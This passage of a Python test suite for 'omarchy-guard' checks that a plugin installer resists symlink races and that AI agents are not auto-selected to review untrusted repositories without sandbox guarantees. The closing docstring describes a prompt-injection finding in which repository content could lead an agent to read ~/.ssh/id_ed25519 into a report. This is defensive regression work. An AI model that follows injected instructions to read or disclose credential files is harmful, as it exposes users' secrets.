        og.os.write = lambda fd, data: (_ for _ in ()).throw(
            OSError(errno.ENOSPC, "no space left on device"))
        self.addCleanup(lambda: setattr(og.os, "write", real_write))

        exc, _out = self.run_expecting_failure()

        self.assertIn("could not write", str(exc))
        self.assertEqual(self.leftovers(), [])
        self.assertFalse(self.service.exists())

    def test_no_temporary_file_survives_a_rename_failure(self):
        real_rename = og.os.rename
        og.os.rename = lambda *a, **k: (_ for _ in ()).throw(
            OSError(errno.EIO, "injected"))
        self.addCleanup(lambda: setattr(og.os, "rename", real_rename))

        exc, _out = self.run_expecting_failure()

        self.assertEqual(self.leftovers(), [])
        self.assertFalse(self.service.exists())

    def test_the_temporary_name_is_not_predictable(self):
        body = guard_source("_install_unit_file")
        self.assertIn("secrets.token_hex", body)
        self.assertIn("O_EXCL", body)
        self.assertIn("O_NOFOLLOW", body)
        self.assertIn("dir_fd=dir_fd", body, "every step must be fd-relative")

    def test_install_timer_no_longer_uses_write_text(self):
        for name in ("cmd_install_timer", "_install_unit_file"):
            with self.subTest(function=name):
                code = "".join(line for line in guard_source(name).splitlines(True)
                               if not line.lstrip().startswith("#"))
                # Strip the docstring, which names write_text to explain the bug.
                head, _, rest = code.partition('"""')
                doc, _, tail = rest.partition('"""')
                self.assertNotIn(".write_text(", head + tail,
                                 "a unit must not be written through its pathname")
        self.assertIn("_install_unit_file", guard_source("cmd_install_timer"))


class TestStagingIsAdversarySafe(MarketplaceTestCase):
    """The staging directory is attacker-reachable: plugins_dir is writable.

    A predictable staging path (e.g. derived from the pid) can be pre-created
    as a symlink pointing anywhere; every write through it then lands outside
    the plugin directory. `_make_private_dir` removes the predictability with
    `secrets.token_hex`, and claims the name with a single
    `os.mkdir(name, 0o700, dir_fd=...)` — which fails on a name already taken
    rather than writing through a planted symlink. Not `mkdtemp`: the name has
    to be claimed relative to the pinned directory descriptor.
    """

    def setUp(self):
        super().setUp()
        self.plugins = self.home / ".config/omarchy/plugins"
        self.target = self.plugins / "io.github.vltic.guard"
        self.outside = self.tmp / "outside"
        self.outside.mkdir()
        self.sentinel = self.outside / "manifest.json"
        self.sentinel.write_text("SENTINEL — must never be written through")
        self.enable_calls = []

        def fake_run(argv, **kwargs):
            self.enable_calls.append(list(argv))
            return subprocess_result(argv, 0, "")

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    def race_staging(self, hook):
        """Run `hook(stage_name)` right after the staging directory is created."""
        real = og._make_private_dir

        def racing(dir_fd, prefix):
            name = real(dir_fd, prefix)
            hook(name)
            return name

        og._make_private_dir = racing
        self.addCleanup(lambda: setattr(og, "_make_private_dir", _real_make_private_dir))

    def test_staging_path_is_not_predictable_from_the_pid(self):
        src = (REPO_ROOT / "omarchy-guard").read_text()
        body = src[src.index("def _make_private_dir"):]
        body = body[:body.index("\ndef ", 10)]
        self.assertNotIn("os.getpid()", body)
        self.assertIn("secrets.token_hex", body)
        self.assertIn("os.mkdir(name, 0o700, dir_fd=dir_fd)", body,
                      "the claim must be an atomic mkdir relative to the pinned root")

        # Source inspection catches a weaker generator; only running the real
        # thing shows what the generator actually produces.
        self.plugins.mkdir(parents=True, exist_ok=True)
        fd = os.open(self.plugins, os.O_RDONLY | os.O_DIRECTORY)
        try:
            prefix = ".guardstage."
            name = og._make_private_dir(fd, prefix)
            again = og._make_private_dir(fd, prefix)
        finally:
            os.close(fd)

        self.assertTrue(
            re.fullmatch(re.escape(prefix) + "[0-9a-f]{16}", name),
            f"expected {prefix!r} plus 16 hex characters, got {name!r}")
        self.assertNotEqual(name, prefix + str(os.getpid()),
                            "the name must not be the pid-derived form")
        self.assertNotEqual(name, again, "successive names must differ")

    def test_a_planted_symlink_cannot_redirect_writes(self):
        """Plant every plausible staging name as a symlink to an outside dir."""
        self.plugins.mkdir(parents=True)
        for name in (f".{'io.github.vltic.guard'}.guardstage.{os.getpid()}",
                     ".guardstage", ".guardstage.0"):
            (self.plugins / name).symlink_to(self.outside)

        ok, msg = og.install_bar_widget()

        self.assertTrue(ok, msg)
        self.assertEqual(self.sentinel.read_text(),
                         "SENTINEL — must never be written through")
        self.assertEqual(sorted(q.name for q in self.outside.iterdir()),
                         ["manifest.json"], "nothing may be written outside")

    def test_a_planted_symlink_at_the_exact_staging_name_is_refused(self):
        """mkdir(2) is the claim: it fails on a name already taken by a link."""
        self.plugins.mkdir(parents=True)
        fd = os.open(self.plugins, os.O_RDONLY | os.O_DIRECTORY)
        try:
            names = []
            real_token = og.secrets.token_hex

            def one_shot(n):
                token = real_token(n)
                if not names:
                    names.append(token)
                    # Whoever wins the race gets there first, as a symlink.
                    os.symlink(str(self.outside), ".guardstage." + token, dir_fd=fd)
                return token

            og.secrets.token_hex = one_shot
            self.addCleanup(lambda: setattr(og.secrets, "token_hex", real_token))
            name = og._make_private_dir(fd, ".guardstage.")
            self.assertNotEqual(name, ".guardstage." + names[0],
                                "the planted name must not have been reused")
            self.assertEqual(stat_mode(self.plugins / name), 0o700)
            self.assertEqual(sorted(q.name for q in self.outside.iterdir()),
                             ["manifest.json"])
        finally:
            os.close(fd)

    def test_staging_directory_is_private(self):
        """0700: no other user may drop files into a half-built plugin."""
        captured = {}
        self.race_staging(lambda name: captured.update(
            name=name, mode=stat_mode(self.plugins / name)))
        og.install_bar_widget()
        self.assertEqual(captured["mode"], 0o700)

    def test_publish_never_replaces_a_target_that_appears_concurrently(self):
        """os.rename would silently replace an empty directory; RENAME_NOREPLACE
        cannot, and there is no second path that could."""
        def claim(_name):
            # A competing installer wins the name while we are still staging.
            self.target.mkdir(parents=True, exist_ok=True)
            (self.target / "theirs.txt").write_text("another installer got here")

        self.race_staging(claim)

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("appeared while installing", msg)
        self.assertEqual((self.target / "theirs.txt").read_text(),
                         "another installer got here", "must not be replaced")
        self.assertFalse((self.target / "manifest.json").exists())

    def test_no_staging_directory_survives_a_failed_publish(self):
        self.race_staging(lambda _n: self.target.mkdir(parents=True, exist_ok=True))
        og.install_bar_widget()
        leftovers = [q.name for q in self.plugins.iterdir() if "guardstage" in q.name]
        self.assertEqual(leftovers, [])

    def test_files_are_written_with_o_excl_nofollow(self):
        src = (REPO_ROOT / "omarchy-guard").read_text()
        body = src[src.index("def _stage_payload"):]
        body = body[:body.index("\ndef ", 10)]
        self.assertIn("O_EXCL", body)
        self.assertIn("O_NOFOLLOW", body)
        self.assertIn("dir_fd=cur", body, "the write must be relative to a pinned fd")

    # ---- pinned directories -------------------------------------------------

    def test_a_symlinked_plugins_directory_is_refused(self):
        """The plugin root itself is opened O_DIRECTORY|O_NOFOLLOW."""
        self.plugins.parent.mkdir(parents=True, exist_ok=True)
        self.plugins.symlink_to(self.outside)

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("symlink", msg)
        self.assertEqual(sorted(q.name for q in self.outside.iterdir()),
                         ["manifest.json"], "nothing may be written outside")
        self.assertEqual(self.sentinel.read_text(),
                         "SENTINEL — must never be written through")

    def test_a_file_where_the_plugins_directory_belongs_is_refused(self):
        self.plugins.parent.mkdir(parents=True, exist_ok=True)
        self.plugins.write_text("not a directory")
        ok, msg = og.install_bar_widget()
        self.assertFalse(ok)
        self.assertEqual(self.plugins.read_text(), "not a directory")

    def test_a_replaced_intermediate_directory_cannot_redirect_writes(self):
        """O_NOFOLLOW on the file alone would not catch this.

        `widget/` is created inside staging and then reopened. Swapping it for a
        symlink in between is exactly the window an attacker would aim for: the
        final open still carries O_NOFOLLOW, but `widget` is not the final
        component, so without the pinned reopen the write would land outside.
        """
        real_mkdir = og.os.mkdir
        swapped = []

        def swapping_mkdir(name, mode=0o777, *, dir_fd=None):
            real_mkdir(name, mode, dir_fd=dir_fd)
            if name == "widget" and dir_fd is not None:
                os.rmdir(name, dir_fd=dir_fd)
                os.symlink(str(self.outside), name, dir_fd=dir_fd)
                swapped.append(name)

        og.os.mkdir = swapping_mkdir
        self.addCleanup(lambda: setattr(og.os, "mkdir", real_mkdir))

        ok, msg = og.install_bar_widget()

        self.assertEqual(swapped, ["widget"], "the swap did not happen")
        self.assertFalse(ok, msg)
        self.assertEqual(sorted(q.name for q in self.outside.iterdir()),
                         ["manifest.json"], "a write escaped through the link")
        self.assertEqual(self.sentinel.read_text(),
                         "SENTINEL — must never be written through")
        self.assertFalse(self.target.exists(), "nothing may be published")
        self.assertEqual([q.name for q in self.plugins.iterdir()
                          if "guardstage" in q.name], [])

    def test_a_replaced_target_parent_cannot_redirect_publication(self):
        """The plugins directory is swapped for a symlink after it is pinned.

        The descriptor names the inode, so every later step — staging, writing,
        the final rename — still happens in the real directory. If publication
        used the pathname instead, the widget would land in `outside`.
        """
        real_open_dir = og._open_dir_nofollow
        moved = self.plugins.parent / "plugins.real"

        def swapping_open(name, dir_fd=None):
            fd = real_open_dir(name, dir_fd=dir_fd)
            if dir_fd is None and Path(name) == self.plugins:
                os.rename(self.plugins, moved)
                self.plugins.symlink_to(self.outside)
            return fd

        og._open_dir_nofollow = swapping_open
        self.addCleanup(lambda: setattr(og, "_open_dir_nofollow", _real_open_dir_nofollow))

        ok, msg = og.install_bar_widget()

        self.assertTrue(ok, msg)
        self.assertTrue((moved / "io.github.vltic.guard" / "manifest.json").is_file(),
                        "publication must follow the descriptor, not the path")
        self.assertEqual(sorted(q.name for q in self.outside.iterdir()),
                         ["manifest.json"], "nothing may be written outside")
        self.assertEqual(self.sentinel.read_text(),
                         "SENTINEL — must never be written through")

    def test_the_published_payload_contains_no_symlinks(self):
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)
        found = [str(q.relative_to(self.target))
                 for q in self.target.rglob("*") if q.is_symlink()]
        self.assertEqual(found, [], "the validator refuses symlinks in a plugin")
        for rel in og.WIDGET_COPY_FILES:
            self.assertFalse((self.target / rel).is_symlink(), rel)


class TestManualInstallIsComplete(MarketplaceTestCase):
    """A generated manual install must contain every runtime dependency.

    Panel.qml does `import "ExeFallback.js"`, which resolves against the
    *installed* directory. Omitting it produced a plugin that validated (the
    manifest entry point existed) but failed to load.
    """

    def setUp(self):
        super().setUp()
        self.plugins = self.home / ".config/omarchy/plugins"
        self.target = self.plugins / "io.github.vltic.guard"

        def fake_run(argv, **kwargs):
            return subprocess_result(argv, 0, "")

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    def qml_runtime_imports(self, qml_text):
        """Relative file imports a QML file needs at runtime."""
        found = set(re.findall(r'import\s+"([^"]+\.js)"', qml_text))
        found |= set(re.findall(r'Qt\.resolvedUrl\("([^"]+\.qml)"\)', qml_text))
        return found

    def test_payload_lists_exefallback(self):
        self.assertIn("widget/ExeFallback.js", og.WIDGET_COPY_FILES)

    def test_generated_install_contains_every_runtime_dependency(self):
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)
        for rel in og.WIDGET_COPY_FILES:
            self.assertTrue((self.target / rel).is_file(), f"missing {rel}")
        # Every relative import inside the installed QML must resolve on disk.
        for qml in (self.target / "widget").glob("*.qml"):
            for dep in self.qml_runtime_imports(qml.read_text()):
                with self.subTest(qml=qml.name, dep=dep):
                    self.assertTrue((qml.parent / dep).is_file(),
                                    f"{qml.name} imports {dep}, absent from the install")

    def test_installed_copy_is_byte_identical_to_the_repo(self):
        og.install_bar_widget()
        for rel in og.WIDGET_COPY_FILES:
            self.assertEqual((self.target / rel).read_bytes(),
                             (REPO_ROOT / rel).read_bytes(), rel)

    def test_generated_install_matches_the_manifest_entry_point(self):
        og.install_bar_widget()
        manifest = json.loads((self.target / "manifest.json").read_text())
        self.assertTrue((self.target / manifest["entryPoints"]["barWidget"]).is_file())

    def test_generated_install_has_no_symlinks_cli_or_git(self):
        og.install_bar_widget()
        self.assertEqual([str(q) for q in self.target.rglob("*") if q.is_symlink()], [])
        self.assertFalse((self.target / "omarchy-guard").exists())
        self.assertFalse((self.target / ".git").exists())

    def test_reinstall_after_adding_the_new_file_is_idempotent(self):
        og.install_bar_widget()
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)


    def test_generated_install_satisfies_the_validator_rules(self):
        """Mirror of omarchy-plugin-validate. The real binary is run in the
        project's verification step; launching it from a unit test would break
        the offline guarantee, so the rules are re-checked here instead."""
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)
        root = self.target

        manifest_path = root / "manifest.json"
        self.assertTrue(manifest_path.is_file(), "manifest.json must be at the root")
        m = json.loads(manifest_path.read_text())

        self.assertEqual(m["schemaVersion"], 1)
        for field in ("id", "name", "version", "kinds", "entryPoints"):
            self.assertIn(field, m)
        self.assertRegex(m["id"], r"^[A-Za-z0-9][A-Za-z0-9._-]*$")
        self.assertNotIn("..", m["id"])
        self.assertFalse(m["id"].startswith("omarchy."))
        self.assertIsInstance(m["kinds"], list)
        self.assertTrue(m["kinds"])
        self.assertIsInstance(m["entryPoints"], dict)

        for value in m["entryPoints"].values():
            self.assertFalse(value.startswith("/"))
            self.assertNotIn("..", value)
            self.assertNotIn("\n", value)
            self.assertTrue((root / value).is_file(), f"entry point missing: {value}")

        for kind, key in (("bar", "bar"), ("bar-widget", "barWidget"),
                          ("menu", "menu"), ("overlay", "overlay"),
                          ("panel", "panel"), ("service", "service")):
            if kind in m["kinds"]:
                self.assertIn(key, m["entryPoints"], f"kind {kind} needs entryPoints.{key}")

        if "barWidget" in m and "defaultSection" in m.get("barWidget", {}):
            self.assertIn(m["barWidget"]["defaultSection"], ("left", "center", "right"))

        self.assertEqual([str(q) for q in root.rglob("*") if q.is_symlink()], [],
                         "the validator refuses symlinks inside a plugin folder")


class TestPublicationIsAtomic(MarketplaceTestCase):
    """One renameat2, or nothing. There is deliberately no second path.

    The removed fallback claimed the target name with mkdir and moved files in
    one at a time, so a failure part-way had to `shutil.rmtree(target)` — a
    recursive delete of a *pathname* that may have been swapped between the
    mkdir and the failure, with `ignore_errors=True` swallowing the evidence.
    An install that refuses is recoverable; that was not.
    """

    def setUp(self):
        super().setUp()
        self.plugins = self.home / ".config/omarchy/plugins"
        self.target = self.plugins / "io.github.vltic.guard"
        self.outside = self.tmp / "outside"
        self.outside.mkdir()
        (self.outside / "sentinel.txt").write_text("SENTINEL")
        self.outside_before = self.snapshot(self.outside)

        def fake_run(argv, **kwargs):
            return subprocess_result(argv, 0, "")

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    def snapshot(self, root):
        return {str(q.relative_to(root)): (q.read_bytes() if q.is_file() else None)
                for q in sorted(root.rglob("*"))}

    def assert_outside_untouched(self):
        self.assertEqual(self.snapshot(self.outside), self.outside_before)

    def race_staging(self, hook):
        real = og._make_private_dir

        def racing(dir_fd, prefix):
            name = real(dir_fd, prefix)
            hook(name)
            return name

        og._make_private_dir = racing
        self.addCleanup(lambda: setattr(og, "_make_private_dir", _real_make_private_dir))

    def test_renameat2_refuses_to_replace_an_existing_target(self):
        a, b = self.tmp / "a", self.tmp / "b"
        a.mkdir(); b.mkdir()
        (b / "keep").write_text("keep me")
        fd = os.open(self.tmp, os.O_RDONLY | os.O_DIRECTORY)
        try:
            with self.assertRaises(FileExistsError):
                og._renameat2_noreplace(fd, "a", fd, "b")
        finally:
            os.close(fd)
        self.assertEqual((b / "keep").read_text(), "keep me")
        self.assertTrue(a.is_dir(), "the source must be left where it was")

    def test_renameat2_publishes_to_a_free_name(self):
        a = self.tmp / "src"
        a.mkdir()
        (a / "f").write_text("payload")
        fd = os.open(self.tmp, os.O_RDONLY | os.O_DIRECTORY)
        try:
            og._renameat2_noreplace(fd, "src", fd, "dst")
        finally:
            os.close(fd)
        self.assertFalse(a.exists())
        self.assertEqual((self.tmp / "dst" / "f").read_text(), "payload")

    # ---- the only publication operation, and it fails closed ----------------

    def test_there_is_no_second_publication_path(self):
        """The removed fallback is the finding; assert it cannot come back."""
        src = (REPO_ROOT / "omarchy-guard").read_text()
        body = src[src.index("def _publish_staged_widget"):]
        body = body[:body.index("\ndef ", 10)]
        self.assertIn("_renameat2_noreplace", body)
        for banned in ("os.mkdir", "shutil.rmtree", "os.rename(", "manifest_last"):
            self.assertNotIn(banned, body,
                             f"{banned} is a fallback publication path")

    def test_no_code_path_rmtrees_the_target(self):
        src = (REPO_ROOT / "omarchy-guard").read_text()
        body = src[src.index("def install_bar_widget"):src.index("def _enable_widget")]
        self.assertNotIn("shutil.rmtree", body,
                         "a target pathname must never be recursively removed")

    def unsupported_renameat2(self):
        """Make renameat2 report the flag as unavailable, as an old kernel would."""
        def unsupported(*_a, **_k):
            raise og.GuardError(og.RENAMEAT2_UNSUPPORTED)

        og._renameat2_noreplace = unsupported
        self.addCleanup(lambda: setattr(og, "_renameat2_noreplace", _real_renameat2))

    def test_unsupported_renameat2_installs_nothing_at_all(self):
        self.unsupported_renameat2()

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("renameat2", msg)
        self.assertFalse(self.target.exists(), "the target must remain absent")
        self.assertEqual([q.name for q in self.plugins.iterdir()], [],
                         "no staging directory and no partial plugin may remain")
        self.assert_outside_untouched()

    def test_unsupported_renameat2_leaves_an_existing_target_byte_identical(self):
        self.target.mkdir(parents=True)
        before = {}
        for name, body in (("manifest.json", '{"id": "theirs"}'),
                           ("theirs.txt", "another installer"),
                           ("widget", None)):
            if body is None:
                (self.target / name).mkdir()
                (self.target / name / "Panel.qml").write_text("// theirs\n")
                before[f"{name}/Panel.qml"] = "// theirs\n"
            else:
                (self.target / name).write_text(body)
                before[name] = body
        # The target already exists, so publication is not even reached: the
        # contents-differ refusal fires first. Force the publication path by
        # letting the directory appear only once staging has started.
        shutil.rmtree(self.target)
        self.unsupported_renameat2()

        def recreate(_name):
            self.target.mkdir(parents=True)
            for rel, body in before.items():
                dest = self.target / rel
                dest.parent.mkdir(parents=True, exist_ok=True)
                dest.write_text(body)

        self.race_staging(recreate)

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("renameat2", msg)
        for rel, body in before.items():
            self.assertEqual((self.target / rel).read_text(), body,
                             f"{rel} was modified")
        self.assertEqual(
            sorted(str(q.relative_to(self.target)) for q in self.target.rglob("*")),
            sorted(list(before) + ["widget"]),
            "nothing may be added to or removed from the existing target")
        self.assert_outside_untouched()

    def test_unsupported_renameat2_leaves_no_staging_directory(self):
        self.unsupported_renameat2()
        og.install_bar_widget()
        self.assertEqual([q.name for q in self.plugins.iterdir()
                          if "guardstage" in q.name], [])

    def test_a_concurrent_target_and_its_sentinel_survive(self):
        def claim(_name):
            self.target.mkdir(parents=True, exist_ok=True)
            (self.target / "theirs.txt").write_text("another installer")
            (self.target / "manifest.json").write_text('{"id": "theirs"}')

        self.race_staging(claim)

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("appeared while installing", msg)
        self.assertEqual((self.target / "theirs.txt").read_text(), "another installer")
        self.assertEqual(json.loads((self.target / "manifest.json").read_text())["id"],
                         "theirs", "the concurrent manifest must be intact")
        self.assert_outside_untouched()

    def test_an_empty_concurrent_target_is_not_silently_replaced(self):
        """Plain os.rename() *would* replace an empty directory. This must not."""
        self.race_staging(lambda _n: self.target.mkdir(parents=True, exist_ok=True))

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("appeared while installing", msg)
        self.assertTrue(self.target.is_dir())
        self.assertEqual(list(self.target.iterdir()), [])

    def test_the_staged_tree_is_synced_bottom_up_before_publication(self):
        """A directory entry is durable only once its directory is synced.

        Syncing just the staging root left `widget/` present after a crash but
        possibly empty — a published plugin whose QML is missing. Children must
        be synced before the parent that names them, and everything before the
        rename that publishes it.
        """
        events = []
        real_fsync = og.os.fsync
        real_publish = og._publish_staged_widget

        def spy_fsync(fd):
            try:
                kind = "dir" if stat.S_ISDIR(os.fstat(fd).st_mode) else "file"
            except OSError:
                kind = "?"
            events.append(("fsync-" + kind, fd))
            return real_fsync(fd)

        def spy_publish(*a, **k):
            # renameat2 goes through ctypes, so the publish helper is the point
            # the ordering has to be measured against.
            events.append(("rename", None))
            return real_publish(*a, **k)

        og.os.fsync = spy_fsync
        og._publish_staged_widget = spy_publish
        self.addCleanup(lambda: setattr(og.os, "fsync", real_fsync))
        self.addCleanup(
            lambda: setattr(og, "_publish_staged_widget", real_publish))

        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)

        kinds = [e[0] for e in events]
        self.assertIn("rename", kinds)
        rename_at = kinds.index("rename")
        before, after = kinds[:rename_at], kinds[rename_at + 1:]

        # Every payload file is synced, and every staged directory too, all of
        # it strictly before the rename.
        self.assertEqual(before.count("fsync-file"), len(og.WIDGET_COPY_FILES),
                         "a payload file was not synced before publication")
        staged_dirs = 1 + len({rel.rsplit("/", 1)[0]
                               for rel in og.WIDGET_COPY_FILES if "/" in rel})
        self.assertEqual(before.count("fsync-dir"), staged_dirs,
                         "widget/ and the staging root must both be synced")
        # ...and the directory syncs come after the file writes they cover.
        self.assertLess(before.index("fsync-file"), before.index("fsync-dir"))
        # The destination directory is synced after the rename, so the rename
        # itself survives a crash.
        self.assertIn("fsync-dir", after,
                      "the destination directory was not synced after the rename")

    def test_the_staging_root_is_synced_last_of_the_directories(self):
        """Deepest first: `widget/` has to be durable before the root names it."""
        order = []
        real_fsync = og.os.fsync

        def spy(fd):
            try:
                if stat.S_ISDIR(os.fstat(fd).st_mode):
                    order.append(sorted(os.listdir(fd)))
            except OSError:
                pass
            return real_fsync(fd)

        og.os.fsync = spy
        self.addCleanup(lambda: setattr(og.os, "fsync", real_fsync))
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)

        dir_syncs = [d for d in order if d]
        self.assertGreaterEqual(len(dir_syncs), 2)
        self.assertIn("Panel.qml", dir_syncs[0], "widget/ must be synced first")
        self.assertIn("manifest.json", dir_syncs[1], "the root must be synced after")

    def test_short_writes_are_completed(self):
        """os.write may write fewer bytes than requested."""
        real_write = og.os.write
        state = {"first": True}

        def dribbling_write(fd, data):
            if state["first"] and len(data) > 1:
                state["first"] = False
                return real_write(fd, data[:1])      # write only one byte
            return real_write(fd, data)

        og.os.write = dribbling_write
        self.addCleanup(lambda: setattr(og.os, "write", real_write))

        ok, msg = og.install_bar_widget()

        self.assertTrue(ok, msg)
        for rel in og.WIDGET_COPY_FILES:
            self.assertEqual((self.target / rel).read_bytes(),
                             (REPO_ROOT / rel).read_bytes(),
                             f"{rel} was truncated by a short write")

    def test_write_all_raises_on_a_zero_length_write(self):
        import tempfile as _t
        fd, path = _t.mkstemp(dir=self.tmp)
        real_write = og.os.write
        og.os.write = lambda f, d: 0
        self.addCleanup(lambda: setattr(og.os, "write", real_write))
        try:
            with self.assertRaises(OSError):
                og._write_all(fd, b"data")
        finally:
            os.close(fd)

    def test_no_staging_directory_survives_any_path(self):
        og.install_bar_widget()
        self.assertEqual(
            [q.name for q in self.plugins.iterdir() if "guardstage" in q.name], [])


class TestGuardRemainsUnmanaged(GuardTestCase):
    """Guard must not hide itself from its own unmanaged list."""

    def test_no_hardcoded_exclusion_of_the_guard_id(self):
        src = (REPO_ROOT / "omarchy-guard").read_text()
        summary_start = src.index("def cmd_summary")
        summary_end = src.index("def ", summary_start + 10)
        self.assertNotIn("io.github.vltic.guard", src[summary_start:summary_end])

    def test_guard_id_is_never_filtered_from_listings(self):
        """The only place the id may appear is the manifest, not the code."""
        src = (REPO_ROOT / "omarchy-guard").read_text()
        for line in src.splitlines():
            if "io.github.vltic.guard" in line:
                self.fail(f"guard id hardcoded in the CLI: {line.strip()}")


class TestHostSafetyEligibility(GuardTestCase):
    """Automatic selection requires every host-safety guarantee, not just one.

    Gating on read_only_enforced alone let gemini (no confirmed network block)
    and grok (no isolated cwd, no ambient-config block) be chosen silently.
    Gating on writes alone then let claude and copilot be chosen silently while
    their *reads* were unbounded, which is what read_confined closes.
    """

    REQUIRED = ("isolated_cwd", "read_only_enforced", "read_confined",
                "ambient_config_blocked", "network_blocked")

    def setUp(self):
        super().setUp()
        self.tree = self.tmp / "tree"
        self.tree.mkdir()
        (self.tree / "f.txt").write_text("hi")

    def installed(self, *names):
        og.shutil.which = lambda b: ("/usr/bin/" + b) if b in names else None

    def audit(self, agent=None, allow=False):
        report, ok, _q, used = og.run_ai_audit(
            self.tree, "demo", SHA_B, None, None, agent=agent, allow_unsafe=allow)
        return ok, used, report

    def test_required_guarantees_are_exactly_these_five(self):
        self.assertEqual(tuple(og.HOST_SAFETY_GUARANTEES), self.REQUIRED)

    def test_read_confinement_is_a_required_guarantee(self):
        """The fix for the disclosure finding: reads are gated, not just writes."""
        self.assertIn("read_confined", og.HOST_SAFETY_GUARANTEES)
        self.assertIn("read_only_enforced", og.HOST_SAFETY_GUARANTEES)
        self.assertNotEqual("read_confined", "read_only_enforced")

    def test_no_agent_confirms_read_confinement(self):
        """Nobody can fence an agent's reads to the candidate copy today.

        This is a claim about the CLIs, not about this tool: --add-dir and its
        equivalents widen the readable set rather than bounding it. If an agent
        ever earns it, this test is the one to delete — deliberately.
        """
        for name in og.AGENT_PROFILES:
            with self.subTest(agent=name):
                self.assertFalse(
                    og.AGENT_PROFILES[name]["hardening"]["read_confined"],
                    f"{name} claims read confinement; it has to be enforced, "
                    "not asserted")
        self.assertEqual(og.universal_host_gaps(), ["read_confined"])

    def test_every_agent_is_gated_and_nothing_is_eligible(self):
        self.assertEqual(sorted(og.UNSAFE_AGENTS), sorted(og.AGENT_PROFILES))
        eligible = [n for n in og.AGENT_PREFERENCE_ORDER if n not in og.UNSAFE_AGENTS]
        self.assertEqual(eligible, [], "no agent may be auto-selected")

    def test_structured_output_is_not_an_eligibility_gate(self):
        """It is a report-correctness caveat, not a path to the host.

        Proved without leaning on copilot being eligible (nothing is, now):
        copilot lacks structured_output, and structured_output is still not one
        of the reasons it is gated. Were it an eligibility gate it would appear
        in copilot's missing-guarantee list.
        """
        self.assertNotIn("structured_output", og.HOST_SAFETY_GUARANTEES)
        self.assertFalse(
            og.AGENT_PROFILES["copilot"]["hardening"]["structured_output"])
        self.assertNotIn("structured_output", og.missing_host_guarantees("copilot"),
                         "structured_output must never be a reason an agent is gated")
        self.assertEqual(og.missing_host_guarantees("copilot"), ["read_confined"],
                         "copilot is gated on read confinement alone")

    def test_every_eligible_agent_confirms_every_guarantee(self):
        """Vacuous today, and deliberately kept: it is the invariant that has to
        survive an agent becoming eligible again."""
        for name in og.AGENT_PREFERENCE_ORDER:
            if name in og.UNSAFE_AGENTS:
                continue
            with self.subTest(agent=name):
                for g in self.REQUIRED:
                    self.assertTrue(og.AGENT_PROFILES[name]["hardening"][g],
                                    f"{name} is auto-selectable without {g}")

    def test_missing_guarantees_are_reported_per_agent(self):
        self.assertEqual(og.missing_host_guarantees("gemini"),
                         ["read_confined", "network_blocked"])
        self.assertEqual(og.missing_host_guarantees("grok"),
                         ["isolated_cwd", "read_confined", "ambient_config_blocked"])
        self.assertEqual(og.missing_host_guarantees("claude"), ["read_confined"])
        self.assertEqual(og.missing_host_guarantees("copilot"), ["read_confined"])

    def test_gemini_and_grok_are_now_gated(self):
        for name in ("gemini", "grok"):
            with self.subTest(agent=name):
                self.assertIn(name, og.UNSAFE_AGENTS)

    def test_gemini_is_not_auto_selected(self):
        self.installed("gemini")
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)
        self.assertIn("`gemini`", report, "the installed agent must be named")

    def test_grok_is_not_auto_selected(self):
        self.installed("grok")
        ok, used, _ = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)

    def test_gemini_named_alone_is_refused(self):
        self.installed("gemini")
        ok, _used, report = self.audit(agent="gemini")
        self.assertFalse(ok)
        self.assertIn("--allow-unsafe-agent", report)
        self.assertIn("network_blocked", report, "name the missing guarantee")

    def test_grok_named_alone_is_refused(self):
        self.installed("grok")
        ok, _used, report = self.audit(agent="grok")
        self.assertFalse(ok)
        self.assertIn("isolated_cwd", report)

    def test_gemini_needs_both_the_name_and_the_override(self):
        self.installed("gemini")
        with self.assertRaises(SubprocessLaunched):
            self.audit(agent="gemini", allow=True)

    def test_grok_needs_both_the_name_and_the_override(self):
        self.installed("grok")
        with self.assertRaises(SubprocessLaunched):
            self.audit(agent="grok", allow=True)

    def test_override_alone_never_widens_automatic_selection(self):
        """The central invariant: --allow-unsafe-agent is not a selection flag."""
        for combo in (("gemini",), ("grok",), ("gemini", "grok"),
                      ("codex", "gemini", "grok", "opencode", "crush")):
            with self.subTest(installed=combo):
                self.installed(*combo)
                ok, used, _ = self.audit(allow=True)
                self.assertFalse(ok)
                self.assertIsNone(used, "override must not auto-select")

    def test_override_env_alone_never_widens_automatic_selection(self):
        self.installed("gemini", "grok")
        os.environ["OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"] = "1"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", None))
        ok, used, _ = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)

    def test_no_agent_wins_automatic_selection_any_more(self):
        """copilot used to be picked here, ahead of the gated agents. It is now
        gated itself, so the whole race is gone and nothing launches."""
        self.installed("copilot", "gemini", "grok")
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)
        for name in ("`copilot`", "`gemini`", "`grok`"):
            self.assertIn(name, report)


class TestReadConfinementIsOptIn(GuardTestCase):
    """Regression suite for the read-confinement disclosure finding.

    Reported against 547e82c: `review` auto-selected claude or copilot for
    untrusted repository content while granting Read/Grep/Glob, keeping $HOME,
    and layering in that agent's provider credentials — with no enforced
    boundary confining reads to the candidate copy. Repository prompt injection
    could therefore ask for `~/.ssh/id_ed25519` by absolute path and have the
    contents written into the triage report.

